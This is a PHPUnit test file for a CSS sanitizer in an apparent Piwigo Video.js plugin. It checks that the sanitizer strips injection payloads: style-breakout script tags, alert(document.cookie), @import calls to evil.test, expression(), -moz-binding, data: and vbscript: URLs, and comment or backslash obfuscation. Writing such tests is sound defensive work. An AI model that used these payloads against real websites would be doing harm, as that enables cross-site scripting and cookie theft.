<?php
declare(strict_types=1);

namespace PiwigoVideoJs\Tests\Unit\Phase0;

use PHPUnit\Framework\TestCase;
use VjsCssSanitizer;

final class CssSanitizerTest extends TestCase
{
    public function testSanitizePreservesSafeVideoJsStyles(): void
    {
        $css = ".video-js {\n\tborder-radius: 6px;\n\tbackground-color: #111;\n}\n.vjs-big-play-button { opacity: 0.85; }";

        self::assertSame($css, VjsCssSanitizer::sanitize($css));
    }

    public function testSanitizeBlocksStyleBreakoutScriptAndHtmlTags(): void
    {
        $payload = "/* bypass */</style><svg onload=alert(1)>@import url('https://evil.test/x.css'); .vjs{color:red; background:url(javascript:alert(1));}";
        $clean = VjsCssSanitizer::sanitize($payload);

        self::assertStringNotContainsString('<', $clean);
        self::assertStringNotContainsString('>', $clean);
        self::assertStringNotContainsString('</style', strtolower($clean));
        self::assertStringNotContainsString('onload=', strtolower($clean));
        self::assertStringNotContainsString('@import', strtolower($clean));
        self::assertStringNotContainsString('javascript:', strtolower($clean));
        self::assertStringContainsString('color:red', $clean);

        $scriptBreakout = '</style><script>alert(document.cookie)</script>.video-js { margin: 0 auto; }';
        $cleanScript = VjsCssSanitizer::sanitize($scriptBreakout);
        self::assertStringNotContainsString('<script', strtolower($cleanScript));
        self::assertStringNotContainsString('alert(document.cookie)', $cleanScript);
        self::assertStringContainsString('margin: 0 auto;', $cleanScript);
    }

    public function testSanitizeBlocksDangerousAtRulesExpressionsAndUrls(): void
    {
        $payload = implode("\n", [
            '@import url("https://evil.test/steal.css");',
            "@import 'https://evil.test/no-semicolon.css'",
            '@charset "utf-7";',
            '.a { width: expression(alert(1)); }',
            '.b { behavior: url(xss.htc); }',
            '.c { -moz-binding: url("http://evil.test/xbl.xml#xss"); }',
            '.d { background: url(data:text/html;base64,PHNjcmlwdD4=); }',
            '.e { background: url("vbscript:msgbox(1)"); }',
            '.ok { display: block; }',
        ]);

        $clean = VjsCssSanitizer::sanitize($payload);
        $lower = strtolower($clean);

        self::assertStringNotContainsString('@import', $lower);
        self::assertStringNotContainsString('@charset', $lower);
        self::assertStringNotContainsString('expression(', $lower);
        self::assertStringNotContainsString('behavior:', $lower);
        self::assertStringNotContainsString('-moz-binding:', $lower);
        self::assertStringNotContainsString('data:', $lower);
        self::assertStringNotContainsString('vbscript:', $lower);
        self::assertStringContainsString('display: block;', $clean);
    }

    public function testSanitizeNeutralizesCommentAndBackslashObfuscation(): void
    {
        $obfuscated = "@imp/*comment*/ort url(https://evil.test/x.css);\n"
            . ".x { width: e\\xpression(alert(1)); height: \\65 xpression(alert(2)); }\n"
            . "/* unclosed comment </style><script>alert(3)</script>";

        $clean = VjsCssSanitizer::sanitize($obfuscated);
        $lower = strtolower($clean);

        self::assertStringNotContainsString('@import', $lower);
        self::assertStringNotContainsString('expression(', $lower);
        self::assertStringNotContainsString('<script', $lower);
        self::assertStringNotContainsString('</style', $lower);
    }

    public function testSanitizeEnforcesSizeLimitAndStripsControlBytes(): void
    {
        $withControls = ".vjs\0 { color:\x01 blue;\n\tpadding: 4px; }";
        $cleanControls = VjsCssSanitizer::sanitize($withControls);
        self::assertStringNotContainsString("\0", $cleanControls);
        self::assertStringNotContainsString("\x01", $cleanControls);
        self::assertStringContainsString("color: blue;\n\tpadding: 4px;", $cleanControls);

        $oversized = str_repeat('.a{color:red;}', 2000); // 28,000 bytes
        $cleanOversized = VjsCssSanitizer::sanitize($oversized);
        self::assertLessThanOrEqual(16384, strlen($cleanOversized));
    }
}
